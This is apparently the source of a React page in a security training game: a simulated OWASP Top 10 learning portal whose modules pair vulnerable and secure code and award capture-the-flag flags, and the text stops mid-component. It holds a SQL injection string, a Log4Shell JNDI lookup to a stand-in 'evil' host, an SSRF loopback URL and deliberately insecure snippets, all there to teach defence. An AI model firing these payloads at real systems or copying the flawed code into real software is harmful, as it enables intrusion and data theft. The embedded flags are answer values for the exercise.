import { useState } from "react";

import { useBrowser } from "../browserCtx";
import { useHunt } from "../../context/hunt";
import { BrowserChrome } from "../SimBrowser";

const TOP10 = [
  {
    id: "owasp-acl",
    code: "A01",
    title: "Broken Access Control",
    short: "Users can act beyond their permissions",
    path: "a01-broken-access-control",
    difficulty: 2,
    time: "20 min",
    flag: "FLAG{ac1_cust0mer_1d0r}",
    overview:
      "Access control enforces who can act on what. Broken access control means those checks are missing, weak, or trusted to the UI — so users can read or modify data they shouldn't. It holds the #1 spot in the 2021 OWASP Top 10 because it is both common and devastating.",
    scenario: {
      title: "Freelance marketplace invoice",
      steps: [
        ["Seller uploads an invoice", "authenticated user"],
        ["URL carries the record id", "/invoice?id=105"],
        ["App checks 'logged in?'", "but never ownership"],
        ["Attacker opens id 104", "another seller's earnings"],
      ],
    },
    chain: [
      "Attacker guesses a record id",
      "No object-level ownership check",
      "Record loaded from the database",
      "Sensitive data returned to the wrong user",
      "Another user's data exposed",
      "Privilege escalation follows",
    ],
    flow: [
      ["User", "crafted URL with another user's id"],
      ["Web App", "checks session, not ownership"],
      ["Database", "returns the requested record"],
      ["Outcome", "unauthorized data exposure"],
    ],
    why: [
      "Authorization enforced in the UI, not the server",
      "Object-level checks missing",
      "Direct object references exposed in URLs",
      "Admin functions reachable by any role",
      "Caching or history reveals skipped pages",
    ],
    impact: [
      ["🔓", "Privilege Escalation"],
      ["📂", "Unauthorized Data Access"],
      ["✍️", "Data Tampering"],
      ["🧾", "Compliance Breach"],
    ],
    prevention: [
      "Server-side authorization on every request",
      "Object-level access checks",
      "Deny by default",
      "Rate limit and log failed access",
      "Avoid direct object references",
      "Test the app as every role",
    ],
    snippet: {
      vulnerable: {
        label: "JavaScript · missing ownership check",
        code: "if (req.user) {\n  const inv = db.invoices.get(req.params.id);\n  res.json(inv);\n}",
      },
      secure: {
        label: "JavaScript · verified ownership",
        code: "const inv = db.invoices.get(req.params.id);\nif (inv.ownerId !== req.user.id) return 403;\nres.json(inv);",
      },
    },
    detection: ["SAST", "DAST", "Role-based manual testing", "Penetration testing"],
    tools: ["Burp Suite", "OWASP ZAP", "Postman", "AuthMatrix"],
    checklist: [
      "Authorize every object access server-side",
      "Deny-by-default policies",
      "Test as every role",
      "Log and alert denied access",
      "Avoid exposing raw record ids",
    ],
    summary: { severity: "Critical", risk: "High", difficulty: "Low", business: "Very High", rank: "A01" },
  },
  {
    id: "owasp-crypto",
    code: "A02",
    title: "Cryptographic Failures",
    short: "Sensitive data not protected",
    path: "a02-cryptographic-failures",
    difficulty: 3,
    time: "25 min",
    flag: "FLAG{w34k_crypt0_p4y}",
    overview:
      "Sensitive data must be protected in transit and at rest. Cryptographic failures happen when data is stored or transmitted without strong encryption — plaintext passwords, weak hashes, hardcoded keys, or forced downgrades to insecure protocols.",
    scenario: {
      title: "Health app password leak",
      steps: [
        ["Patient signs up", "password typed in browser"],
        ["Password stored", "plaintext / unsalted MD5"],
        ["Backup is exposed", "database dumped online"],
        ["Attacker cracks hashes", "accounts reused across sites"],
      ],
    },
    chain: [
      "Sensitive data collected",
      "Stored without strong encryption",
      "Weak or unsalted hashing",
      "Database or traffic leaked",
      "Plaintext credentials exposed",
      "Accounts compromised",
    ],
    flow: [
      ["Client", "sends data over weak transport"],
      ["Server", "stores plaintext or weak hash"],
      ["Storage", "no encryption at rest"],
      ["Outcome", "data readable after any leak"],
    ],
    why: [
      "Data stored in plaintext",
      "Weak hashing (MD5, SHA-1, unsalted)",
      "Hardcoded keys and secrets in code",
      "No TLS, or weak ciphers allowed",
      "Sensitive fields written to logs",
    ],
    impact: [
      ["🔐", "Data Breach"],
      ["💳", "Financial Loss"],
      ["🧾", "Regulatory Fines"],
      ["👤", "Identity Theft"],
    ],
    prevention: [
      "Encrypt data in transit (TLS 1.2+)",
      "Encrypt data at rest",
      "Strong adaptive hashes (bcrypt, argon2)",
      "Never store secrets in source code",
      "Classify data by sensitivity",
      "Rotate keys on a schedule",
    ],
    snippet: {
      vulnerable: {
        label: "PHP · broken hashing",
        code: "$hash = md5($password);",
      },
      secure: {
        label: "PHP · adaptive hashing",
        code: "$hash = password_hash($password, PASSWORD_BCRYPT);",
      },
    },
    detection: ["Data flow analysis", "Secret scanning", "DAST", "Configuration review"],
    tools: ["OWASP ZAP", "Gitleaks", "TruffleHog", "OpenSSL"],
    checklist: [
      "TLS everywhere",
      "Encrypt data at rest",
      "bcrypt or argon2 for passwords",
      "No secrets in code",
      "Data classified by sensitivity",
    ],
    summary: { severity: "Critical", risk: "High", difficulty: "Medium", business: "Very High", rank: "A02" },
  },
  {
    id: "owasp-injection",
    code: "A03",
    title: "Injection",
    short: "Untrusted input interpreted as code",
    path: "a03-injection",
    difficulty: 4,
    time: "30 min",
    flag: "FLAG{1nj3ct10n_5ql}",
    overview:
      "Injection vulnerabilities occur when untrusted user input is interpreted as commands or queries by an application. SQL Injection is the most common example.",
    scenario: {
      title: "Coffee shop website",
      steps: [
        ["Customer searches", "'Milk'"],
        ["Application sends query", "concatenated SQL string"],
        ["Database returns products", "matching rows"],
        ["Unsafe input changes query", "' OR '1'='1"],
        ["Unauthorized data access", "entire table returned"],
      ],
    },
    chain: [
      "User Input",
      "No Validation",
      "SQL Query Modified",
      "Database Executed",
      "Sensitive Data Retrieved",
      "Administrator Account Compromised",
    ],
    flow: [
      ["User", "crafted input"],
      ["Web App", "no validation, dynamic query"],
      ["Database", "executes modified SQL"],
      ["Sensitive Data", "retrieved and exposed"],
    ],
    why: [
      "User input isn't validated",
      "Dynamic SQL strings built by hand",
      "No prepared statements",
      "Poor secure coding practices",
    ],
    impact: [
      ["🔓", "Authentication Bypass"],
      ["📂", "Database Disclosure"],
      ["🗑", "Data Modification"],
      ["❌", "Data Deletion"],
      ["⚠", "Complete Server Compromise"],
    ],
    prevention: [
      "Prepared Statements",
      "Parameterized Queries",
      "Input Validation",
      "Least Privilege",
      "Stored Procedures",
      "Web Application Firewall",
      "Logging & Monitoring",
    ],
    snippet: {
      vulnerable: {
        label: "SQL · string concatenation",
        code: "SELECT * FROM users\nWHERE username = 'input';\n-- attacker sends: ' OR '1'='1",
      },
      secure: {
        label: "SQL · parameterized query",
        code: "SELECT * FROM users\nWHERE username = ?;\n-- bound parameter, input stays data",
      },
    },
    detection: ["Static Code Analysis", "Dynamic Testing", "SAST", "DAST", "Penetration Testing"],
    tools: ["Burp Suite", "OWASP ZAP", "SQLMap (authorized testing)", "Nmap", "Nikto"],
    checklist: [
      "Validate Input",
      "Escape Output",
      "Use Prepared Statements",
      "Disable Verbose Errors",
      "Review Logs",
      "Secure",
    ],
    summary: { severity: "Critical", risk: "High", difficulty: "Medium", business: "Very High", rank: "A03" },
  },
  {
    id: "owasp-design",
    code: "A04",
    title: "Insecure Design",
    short: "Security never designed in",
    path: "a04-insecure-design",
    difficulty: 4,
    time: "30 min",
    flag: "FLAG{1ns3cur3_d3s1gn}",
    overview:
      "Insecure design is a structural flaw: security was never designed in. It is not a coding bug but a missing control at the architecture level — trust boundaries, threat models, and business rules that fail under pressure.",
    scenario: {
      title: "Guessable password reset",
      steps: [
        ["User requests a reset", "email + phone verified"],
        ["Token is 4 digits", "only 10,000 possibilities"],
        ["No rate limiting", "unlimited guesses allowed"],
        ["Attacker brute-forces", "minutes of automation"],
        ["Account taken over", "reset token accepted"],
      ],
    },
    chain: [
      "Business rule left undefined",
      "Guessable token generated",
      "No rate limiting designed in",
      "Automated brute force succeeds",
      "Account takeover",
      "Fraud and data exposure",
    ],
    flow: [
      ["Design", "no threat model written"],
      ["Feature", "guessable reset token"],
      ["Runtime", "no rate limiting"],
      ["Outcome", "automated takeover"],
    ],
    why: [
      "No threat modeling at design time",
      "Business logic never tested adversarially",
      "Security requirements missing from specs",
      "Security bolted on after launch",
    ],
    impact: [
      ["🧩", "Business Logic Abuse"],
      ["🏦", "Financial Fraud"],
      ["🔑", "Account Takeover"],
      ["📉", "Reputation Damage"],
    ],
    prevention: [
      "Threat modeling at design time",
      "Secure design patterns",
      "Security requirements per feature",
      "Test business logic adversarially",
      "Least privilege by design",
    ],
    snippet: {
      vulnerable: {
        label: "JavaScript · guessable token",
        code: "resetToken = String(Math.floor(\n  Math.random() * 10000\n)).padStart(4, '0');",
      },
      secure: {
        label: "JavaScript · cryptographically safe",
        code: "resetToken = crypto.randomBytes(32)\n  .toString('hex');\n// + rate limit 3 attempts / hour",
      },
    },
    detection: ["Threat modeling", "Business logic tests", "Adversarial review", "Architecture review"],
    tools: ["Threat Dragon", "OWASP Threat Modeling", "Fuzzing tools", "Design reviews"],
    checklist: [
      "Threat model new features",
      "Security requirements written down",
      "Business rules tested adversarially",
      "Rate limits designed in",
      "Least privilege by default",
    ],
    summary: { severity: "High", risk: "High", difficulty: "High", business: "High", rank: "A04" },
  },
  {
    id: "owasp-misconfig",
    code: "A05",
    title: "Security Misconfiguration",
    short: "Defaults, debug mode, missing headers",
    path: "a05-security-misconfiguration",
    difficulty: 2,
    time: "15 min",
    flag: "FLAG{d3f4ult_cr3ds_1n}",
    overview:
      "Misconfiguration is the easiest way in: default passwords, debug consoles in production, directory listing, verbose errors, and missing security headers. Fixing configuration is cheap and prevents a huge share of breaches.",
    scenario: {
      title: "Server running on defaults",
      steps: [
        ["Server installed", "default admin / admin"],
        ["Debug mode enabled", "stack traces in production"],
        ["Directory listing on", "source files browsable"],
        ["Security headers missing", "clickjacking, weaker XSS defense"],
      ],
    },
    chain: [
      "Default configuration shipped",
      "Debug and verbose errors enabled",
      "Secrets and source exposed",
      "Security headers missing",
      "Full compromise vector opens",
    ],
    flow: [
      ["Admin", "deploys with default settings"],
      ["Server", "debug + directory listing enabled"],
      ["Attacker", "reads config, files, stack traces"],
      ["Outcome", "unauthorized access"],
    ],
    why: [
      "Default credentials never changed",
      "Debug / verbose errors left on",
      "Directory listing enabled",
      "Security headers not set",
      "No hardening baseline",
    ],
    impact: [
      ["🎯", "Easy Initial Foothold"],
      ["📜", "Source & Config Disclosure"],
      ["🔧", "Environment Manipulation"],
      ["🚪", "Backdoors Left Open"],
    ],
    prevention: [
      "Hardening baselines",
      "Automated config scanning",
      "Disable debug in production",
      "Remove default accounts",
      "Set security headers (CSP, HSTS)",
      "Repeatable, immutable builds",
    ],
    snippet: {
      vulnerable: {
        label: "Node.js · debug left on",
        code: "const app = express();\napp.use(express.static('public'));\napp.listen(3000);",
      },
      secure: {
        label: "Node.js · config gate + headers",
        code: "if (env === 'production') {\n  debugMode = false;\n  app.use(securityHeaders());\n}",
      },
    },
    detection: ["Config scanners", "Header checks", "DAST", "Baseline audits"],
    tools: ["CIS Benchmarks", "SecurityHeaders.com", "OWASP ZAP", "Lynis"],
    checklist: [
      "Change default credentials",
      "Debug mode off in production",
      "Directory listing disabled",
      "Security headers set",
      "Automated config scanning",
    ],
    summary: { severity: "High", risk: "Medium", difficulty: "Low", business: "High", rank: "A05" },
  },
  {
    id: "owasp-components",
    code: "A06",
    title: "Vulnerable and Outdated Components",
    short: "Known holes in dependencies",
    path: "a06-vulnerable-components",
    difficulty: 2,
    time: "20 min",
    flag: "FLAG{outd4t3d_l0g4j}",
    overview:
      "Modern apps are built on libraries and frameworks. Vulnerable components are known, unpatched weaknesses in those dependencies — the 2021 Log4Shell breach showed how one unpatched library can take down thousands of systems.",
    scenario: {
      title: "Log4j — Log4Shell",
      steps: [
        ["App logs a search", "user-controlled string"],
        ["Log4j interprets JNDI", "${jndi:ldap://evil}"],
        ["Attacker server replies", "malicious Java class"],
        ["Class loads in the app JVM", "remote code execution"],
      ],
    },
    chain: [
      "Dependency carries a known CVE",
      "Patch never applied",
      "Untrusted input reaches the library",
      "Exploit payload executes",
      "Remote code execution",
    ],
    flow: [
      ["Attacker", "crafted log string"],
      ["Library", "vulnerable Log4j version"],
      ["JVM", "loads attacker's class"],
      ["Outcome", "RCE on the server"],
    ],
    why: [
      "Dependencies not tracked",
      "Patches not applied on schedule",
      "No software bill of materials",
      "Unused dependencies kept around",
    ],
    impact: [
      ["🧨", "Remote Code Execution"],
      ["📉", "System Downtime"],
      ["🔗", "Supply Chain Spread"],
      ["💰", "Financial Loss"],
    ],
    prevention: [
      "Maintain a Software Bill of Materials",
      "Track CVEs continuously",
      "Patch within an SLA",
      "Pin and verify versions",
      "Remove unused dependencies",
      "Follow vendor advisories",
    ],
    snippet: {
      vulnerable: {
        label: "package.json · outdated library",
        code: '"log4j": "2.14.0"  // CVE-2021-44228',
      },
      secure: {
        label: "package.json · patched + audited",
        code: '"log4j": "2.17.1"  // patched\n// plus: npm audit / OSV scanner in CI',
      },
    },
    detection: ["SCA scanners", "CVE feeds", "npm audit", "Vendor advisories"],
    tools: ["OWASP Dependency-Check", "Snyk", "Dependabot", "OSV Scanner"],
    checklist: [
      "Inventory all components",
      "SBOM maintained",
      "CVEs tracked",
      "Patch policy with SLA",
      "Automated dependency scanning",
    ],
    summary: { severity: "Critical", risk: "High", difficulty: "Low", business: "Very High", rank: "A06" },
  },
  {
    id: "owasp-auth",
    code: "A07",
    title: "Identification and Authentication Failures",
    short: "Weak identity and session controls",
    path: "a07-authentication-failures",
    difficulty: 3,
    time: "25 min",
    flag: "FLAG{pr3d1ct4bl3_s3ss10n}",
    overview:
      "Authentication proves who you are; session management keeps you verified. Failures — weak passwords, no MFA, guessable sessions, no lockout — let attackers impersonate users, including administrators.",
    scenario: {
      title: "Admin panel login",
      steps: [
        ["Attacker finds the login", "admin / admin123"],
        ["No account lockout", "unlimited attempts"],
        ["No MFA", "password alone is enough"],
        ["Session id predictable", "or never rotated on login"],
      ],
    },
    chain: [
      "Weak or default password",
      "No lockout or rate limiting",
      "No MFA for privileged users",
      "Brute force succeeds",
      "Admin impersonation",
    ],
    flow: [
      ["Attacker", "tries default credentials"],
      ["Login", "no rate limiting, no MFA"],
      ["Session", "predictable or long-lived"],
      ["Outcome", "impersonation"],
    ],
    why: [
      "Default or weak passwords",
      "No MFA",
      "No account lockout",
      "Predictable session ids",
      "No session rotation on privilege change",
    ],
    impact: [
      ["🕵️", "Impersonation"],
      ["🔑", "Account Takeover"],
      ["🏢", "Admin Compromise"],
      ["🧾", "Credential Stuffing Risk"],
    ],
    prevention: [
      "Strong password policy",
      "MFA for privileged users",
      "Account lockout and rate limits",
      "Random session ids in HttpOnly cookies",
      "Rotate session on login",
      "Check passwords against breach lists",
    ],
    snippet: {
      vulnerable: {
        label: "JavaScript · no lockout, no rotation",
        code: "if (pass === stored) {\n  startSession(user.id);\n}",
      },
      secure: {
        label: "JavaScript · lockout + MFA + rotation",
        code: "if (!lockout.check(user)) return 429;\nif (verify(user, pass) && mfa.ok(user, token)) {\n  rotateSession(user);\n}",
      },
    },
    detection: ["Brute force detection", "Login audit logs", "Session analysis", "Red team testing"],
    tools: ["Burp Intruder", "Hydra (authorized)", "Fail2ban", "SIEM"],
    checklist: [
      "MFA enabled",
      "Lockout configured",
      "Sessions random and rotated",
      "HttpOnly cookies",
      "Breached-password checks",
    ],
    summary: { severity: "Critical", risk: "High", difficulty: "Medium", business: "Very High", rank: "A07" },
  },
  {
    id: "owasp-integrity",
    code: "A08",
    title: "Software and Data Integrity Failures",
    short: "Code and data not verified",
    path: "a08-integrity-failures",
    difficulty: 3,
    time: "25 min",
    flag: "FLAG{unv3r1f1ed_upd4t3}",
    overview:
      "Integrity means data and code are exactly what they claim to be. Failures appear when software is installed unsigned, updates come from untrusted sources, or serialized data is trusted without verification.",
    scenario: {
      title: "Auto-update client",
      steps: [
        ["App checks for updates", "plain HTTP, no signature"],
        ["Attacker on the network", "injects a fake update"],
        ["Update downloaded", "no integrity check"],
        ["App installs the file", "runs as the user"],
      ],
    },
    chain: [
      "Update channel insecure",
      "No signature verification",
      "Malicious update injected",
      "Installed silently",
      "Arbitrary code execution",
    ],
    flow: [
      ["App", "fetches update over HTTP"],
      ["Network", "MITM swaps the payload"],
      ["App", "installs without verifying"],
      ["Outcome", "malicious code runs"],
    ],
    why: [
      "Unsigned software and updates",
      "Insecure update channels",
      "No integrity checks on serialized data",
      "Untrusted inputs into CI/CD",
      "No provenance tracking",
    ],
    impact: [
      ["📦", "Malicious Updates"],
      ["🤖", "Remote Code Execution"],
      ["🏗️", "CI/CD Compromise"],
      ["🔗", "Supply Chain Attack"],
    ],
    prevention: [
      "Sign artifacts and updates",
      "TLS with certificate pinning",
      "Verify checksums and signatures",
      "Harden CI/CD pipelines",
      "Trusted package sources only",
      "SBOM with provenance",
    ],
    snippet: {
      vulnerable: {
        label: "JavaScript · unsigned download",
        code: "download('http://updates.example/app.exe');",
      },
      secure: {
        label: "JavaScript · verified signature",
        code: "const ok = verifySignature(downloaded, PUBKEY);\nif (!ok) abort();",
      },
    },
    detection: ["Provenance verification", "CI/CD auditing", "Supply chain tools", "Signature checks"],
    tools: ["sigstore / cosign", "SLSA framework", "OWASP Dependency-Check", "Notary"],
    checklist: [
      "Sign everything",
      "Verify before install",
      "Secure update channel",
      "Hardened CI/CD",
      "Trusted sources only",
    ],
    summary: { severity: "High", risk: "High", difficulty: "Medium", business: "High", rank: "A08" },
  },
  {
    id: "owasp-logging",
    code: "A09",
    title: "Security Logging and Monitoring Failures",
    short: "Attacks you can't see",
    path: "a09-logging-monitoring",
    difficulty: 3,
    time: "20 min",
    flag: "FLAG{n0_l0gg1ng_m0n1t0r1ng}",
    overview:
      "You can't stop what you can't see. Logging and monitoring failures mean attacks go unnoticed for months — breaches are found by outsiders, not your team, because events weren't logged, alerting was broken, or logs weren't protected.",
    scenario: {
      title: "The quiet breach",
      steps: [
        ["Attacker probes logins", "no failed-login alarm"],
        ["Lateral movement", "not logged anywhere"],
        ["Data exfiltration", "no egress alert"],
        ["Breach discovered", "by the media, months later"],
      ],
    },
    chain: [
      "Events not logged",
      "No alerting configured",
      "Logs unprotected and scattered",
      "Attack stays invisible",
      "Long dwell time",
    ],
    flow: [
      ["Event", "login failure / bulk download"],
      ["System", "no log entry written"],
      ["Team", "no alert fired"],
      ["Outcome", "attack invisible"],
    ],
    why: [
      "Critical events not logged",
      "No alert thresholds",
      "Logs not centralized or protected",
      "No incident response plan",
      "Monitoring only checks uptime",
    ],
    impact: [
      ["🕳️", "Invisible Attacks"],
      ["⏳", "Long Dwell Time"],
      ["📛", "Delayed Response"],
      ["🧾", "Compliance Failure"],
    ],
    prevention: [
      "Log logins, admin actions, failures",
      "Centralize logs in a SIEM",
      "Alert on anomalies",
      "Protect log integrity",
      "Test incident response regularly",
      "Define retention policy",
    ],
    snippet: {
      vulnerable: {
        label: "JavaScript · swallowed error",
        code: "catch (e) {\n  // nothing logged\n}",
      },
      secure: {
        label: "JavaScript · logged and alerted",
        code: "catch (e) {\n  logger.warn('action failed', { user, action, ts });\n  alert('auth_anomaly', req);\n}",
      },
    },
    detection: ["SIEM rules", "Alert testing", "Log review", "Breach simulation"],
    tools: ["Wazuh / ELK", "Falco", "OpenTelemetry", "Incident response tools"],
    checklist: [
      "Critical events logged",
      "SIEM centralized",
      "Alerts configured",
      "Logs write-protected",
      "IR plan rehearsed",
    ],
    summary: { severity: "Medium", risk: "Medium", difficulty: "Medium", business: "High", rank: "A09" },
  },
  {
    id: "owasp-ssrf",
    code: "A10",
    title: "Server-Side Request Forgery",
    short: "Server fooled into fetching internal URLs",
    path: "a10-ssrf",
    difficulty: 3,
    time: "25 min",
    flag: "FLAG{5srf_1nt3rn4l_4cc}",
    overview:
      "SSRF occurs when a server fetches a URL supplied by the user. The request appears to come from inside the network, letting attackers reach internal services, cloud metadata, and other machines that should be unreachable from the internet.",
    scenario: {
      title: "Document preview feature",
      steps: [
        ["User submits a URL", "https://example.com/report"],
        ["Server fetches it", "from inside the network"],
        ["URL points internal", "http://127.0.0.1:9200"],
        ["Server returns internal data", "cloud metadata, admin APIs"],
      ],
    },
    chain: [
      "User-supplied URL",
      "Server-side fetch",
      "No destination allowlist",
      "Internal network reachable",
      "Cloud metadata / internal services exposed",
    ],
    flow: [
      ["User", "supplies a URL"],
      ["Server", "fetches it server-side"],
      ["Internal Network", "now reachable"],
      ["Outcome", "internal data leaked"],
    ],
    why: [
      "Server fetches user-supplied URLs",
      "No destination allowlist",
      "Loopback and private ranges not blocked",
      "No DNS re-validation",
      "Flat, unsegmented networks",
    ],
    impact: [
      ["🕸️", "Internal Access"],
      ["☁️", "Cloud Metadata Theft"],
      ["🔓", "Internal RCE"],
      ["🔗", "Lateral Movement"],
    ],
    prevention: [
      "Allowlist destinations",
      "Block loopback and private ranges",
      "Resolve and re-validate IPs",
      "Route fetches through an egress proxy",
      "Segment internal networks",
    ],
    snippet: {
      vulnerable: {
        label: "JavaScript · blind fetch",
        code: "const res = await fetch(userUrl);",
      },
      secure: {
        label: "JavaScript · validated destination",
        code: "const ip = await dns.lookup(new URL(userUrl).hostname);\nif (isPrivate(ip) || isLoopback(ip)) return 400;\nreturn fetchViaEgressProxy(userUrl);",
      },
    },
    detection: ["DAST", "HTTP fuzzing", "Code review", "Network monitoring"],
    tools: ["Burp Collaborator", "OWASP ZAP", "Interactsh", "SSRFmap (authorized)"],
    checklist: [
      "Destination allowlist",
      "Block private IP ranges",
      "DNS re-validation",
      "Egress proxy",
      "Network segmentation",
    ],
    summary: { severity: "High", risk: "Medium", difficulty: "Medium", business: "High", rank: "A10" },
  },
];

const stars = (n) => "★".repeat(n) + "☆".repeat(5 - n);

function Flow({ steps, cls }) {
  return (
    <div className={`owl-flow ${cls || ""}`}>
      {steps.map(([label, sub], i) => (
        <div className="owl-flow-item" key={i}>
          {i > 0 ? <div className="owl-flow-arrow">▼</div> : null}
          <div className="owl-flow-box">
            <b>{label}</b>
            {sub ? <span>{sub}</span> : null}
          </div>
        </div>
      ))}
    </div>
  );
}

function Chain({ steps }) {
  return (
    <div className="owl-chain">
      {steps.map((s, i) => (
        <div className="owl-chain-step" key={i}>
          <span className="owl-chain-n">{i + 1}</span>
          <span>{s}</span>
          {i < steps.length - 1 ? <span className="owl-chain-arrow">↓</span> : null}
        </div>
      ))}
    </div>
  );
}

function CategoryPage({ cat, done, checked, onToggle, canConfirm, onConfirm }) {
  const anyTicked = Object.values(checked[cat.id] || {}).some(Boolean);
  const status = done ? "Completed" : anyTicked ? "In Progress" : "Not Started";
  const [vuln, setVuln] = useState(true);

  return (
    <div className="owl-page">
      <header className="owl-head">
        <p className="owl-kicker">🛡 OWASP Top 10</p>
        <h2 className="owl-title">
          {cat.code} — {cat.title}
        </h2>
        <div className="owl-head-meta">
          <span>Difficulty: {stars(cat.difficulty)}</span>
          <span>Estimated Time: {cat.time}</span>
          <span className={`owl-status ${done ? "done" : ""}`}>Status: {status}</span>
        </div>
      </header>

      <section className="owl-section">
        <h3 className="owl-section-title">1 · Overview</h3>
        <p className="owl-text">{cat.overview}</p>
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">2 · Real World Scenario</h3>
        <p className="owl-text">
          <b>{cat.scenario.title}</b>
        </p>
        <Flow steps={cat.scenario.steps} cls="scenario" />
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">3 · Attack Chain</h3>
        <Chain steps={cat.chain} />
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">4 · Interactive Diagram</h3>
        <Flow steps={cat.flow} />
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">5 · Why It Happens</h3>
        <ul className="owl-list">
          {cat.why.map((w, i) => (
            <li key={i}>{w}</li>
          ))}
        </ul>
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">6 · Impact</h3>
        <div className="owl-impact">
          {cat.impact.map(([icon, text]) => (
            <div className="owl-impact-card" key={text}>
              <span className="owl-impact-icon">{icon}</span>
              <span>{text}</span>
            </div>
          ))}
        </div>
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">7 · Prevention Measures</h3>
        <div className="owl-prevent">
          {cat.prevention.map((p, i) => (
            <span className="owl-prevent-item" key={i}>
              ✅ {p}
            </span>
          ))}
        </div>
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">8 · Code Comparison</h3>
        <div className="owl-compare">
          <div className={`owl-code-block ${vuln ? "focus" : ""}`} onClick={() => setVuln(true)}>
            <p className="owl-code-label">❌ Vulnerable · {cat.snippet.vulnerable.label}</p>
            <pre className="owl-code">{cat.snippet.vulnerable.code}</pre>
          </div>
          <div className="owl-compare-arrow">↓</div>
          <div className={`owl-code-block ${!vuln ? "focus" : ""}`} onClick={() => setVuln(false)}>
            <p className="owl-code-label">✅ Secure · {cat.snippet.secure.label}</p>
            <pre className="owl-code">{cat.snippet.secure.code}</pre>
          </div>
        </div>
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">9 · Detection</h3>
        <div className="owl-tags">
          {cat.detection.map((d, i) => (
            <span className="owl-tag" key={i}>
              ✔ {d}
            </span>
          ))}
        </div>
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">10 · Tools</h3>
        <div className="owl-tags">
          {cat.tools.map((t, i) => (
            <span className="owl-tag" key={i}>
              🛠 {t}
            </span>
          ))}
        </div>
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">11 · Checklist</h3>
        <div className="owl-check">
          {cat.checklist.map((c, i) => {
            const ticked = Boolean(checked[cat.id]?.[i]);
            return (
              <label className={`owl-check-item ${ticked ? "on" : ""}`} key={i}>
                <input
                  type="checkbox"
                  checked={ticked}
                  onChange={() => onToggle(cat.id, i)}
                />
                {c}
              </label>
            );
          })}
        </div>
        {canConfirm ? (
          <button className="owl-confirm" onClick={() => onConfirm(cat)}>
            Confirm mastery — {cat.code}
          </button>
        ) : (
          <p className="owl-muted">
            Tick every checklist item to confirm this module.
          </p>
        )}
        {done ? (
          <div className="owl-done-note">
            ✔ Module completed — finding registered in your report.
          </div>
        ) : null}
      </section>

      <section className="owl-section">
        <h3 className="owl-section-title">12 · Quick Summary</h3>
        <div className="owl-summary">
          <div className="owl-summary-row">
            <span>Severity</span>
            <b>{cat.summary.severity}</b>
          </div>
          <div className="owl-summary-row">
            <span>Risk</span>
            <b>{cat.summary.risk}</b>
          </div>
          <div className="owl-summary-row">
            <span>Difficulty</span>
            <b>{cat.summary.difficulty}</b>
          </div>
          <div className="owl-summary-row">
            <span>Business Impact</span>
            <b>{cat.summary.business}</b>
          </div>
          <div className="owl-summary-row">
            <span>OWASP Rank</span>
            <b>{cat.summary.rank}</b>
          </div>
        </div>
      </section>
    </div>
  );
}

function OverviewPage({ onNavigate }) {
  const { isCaptured } = useHunt();
  const total = TOP10.filter((c) => isCaptured("owasp", c.id)).length;

  return (
    <div className="owl-page">
      <header className="owl-head">
        <p className="owl-kicker">🛡 OWASP Top 10</p>
        <h2 className="owl-title">The OWASP Top 10 — learning portal</h2>
        <div className="owl-head-meta">
          <span>10 modules</span>
          <span>{total}/10 completed</span>
        </div>
      </header>

      <section className="owl-section">
        <p className="owl-text">
          Each of the ten modules follows the same structure: overview, a real
          world scenario, the attack chain, an interactive diagram, impact,
          prevention, detection, tools and a mastery checklist. Complete a
          checklist and the finding lands in your post-breach report — the same
          flags you can also earn by exploiting the vulnerable corporate
          portal.
        </p>
      </section>

      <div className="owl-cards">
        {TOP10.map((c) => {
          const done = isCaptured("owasp", c.id);
          return (
            <button
              className={`owl-card ${done ? "done" : ""}`}
              key={c.id}
              onClick={() => onNavigate(`/${c.path}`)}
            >
              <span className="owl-card-code">{c.code}</span>
              <b>{c.title}</b>
              <span className="owl-muted">{c.short}</span>
              <span className="owl-muted">
                {stars(c.difficulty)} · {c.time}
              </span>
              <span className={`owl-status ${done ? "done" : ""}`}>
                {done ? "✔ Completed" : "○ Not started"}
              </span>
            </button>
          );
        })}
      </div>
    </div>
  );
}

export default function OwaspLearn({ onReveal }) {
  const { request, log } = useBrowser();
  const { isCaptured } = useHunt();
  const [raw, setRaw] = useState("https://learn.owasp.org/overview");
  const [path, setPath] = useState("/overview");
  const [page, setPage] = useState("overview");
  const [checked, setChecked] = useState({});

  const navigate = (url) => {
    let u;
    try {
      u = new URL(url);
    } catch {
      return;
    }
    setRaw(u.href);
    const p = u.pathname.split("/")[1] || "overview";
    setPath(u.pathname);
    setPage(p);
    request("GET", u.pathname, TOP10.some((c) => c.path === p) || p === "overview" ? 200 : 404);
  };

  const cat = TOP10.find((c) => c.path === page) || null;

  const toggle = (catId, idx) =>
    setChecked((c) => {
      const arr = { ...(c[catId] || {}) };
      arr[idx] = !arr[idx];
      return { ...c, [catId]: arr };
    });

  const canConfirm = (c) =>
    c.checklist.length > 0 &&
    Array.from({ length: c.checklist.length }).every((_, i) => checked[c.id]?.[i]);

  const confirm = (c) => {
    log(`[+] OWASP module completed: ${c.code} ${c.title} → ${c.flag}`, "ok");
    onReveal(c.id, c.flag);
  };

  return (
    <div className="owl-sp">
      <BrowserChrome url={raw} onNavigate={navigate} editable />
      <div className="owl-shell">
        <aside className="owl-side">
          <button
            className={`owl-side-btn ${!cat ? "on" : ""}`}
            onClick={() => navigate("https://learn.owasp.org/overview")}
          >
            🧭 Overview
          </button>
          {TOP10.map((c) => {
            const done = isCaptured("owasp", c.id);
            return (
              <button
                className={`owl-side-btn ${cat?.id === c.id ? "on" : ""}`}
                key={c.id}
                onClick={() => navigate(`https://learn.owasp.org/${c.path}`)}
              >
                <span className="owl-side-code">{c.code}</span>
                <span className="owl-side-label">{c.title}</span>
                <span className="owl-side-dot">{done ? "✔" : ""}</span>
              </button>
            );
          })}
        </aside>
        <main className="owl-main">
          {cat ? (
            <CategoryPage
              cat={cat}
              done={isCaptured("owasp", cat.id)}
              checked={checked}
              onToggle={toggle}
              canConfirm={canConfirm(cat)}
              onConfirm={confirm}
            />
          ) : (
            <OverviewPage onNavigate={navigate} />
          )}
          {!cat && page !== "overview" ? (
            <div className="owl-page">
              <p className="owl-kicker">404</p>
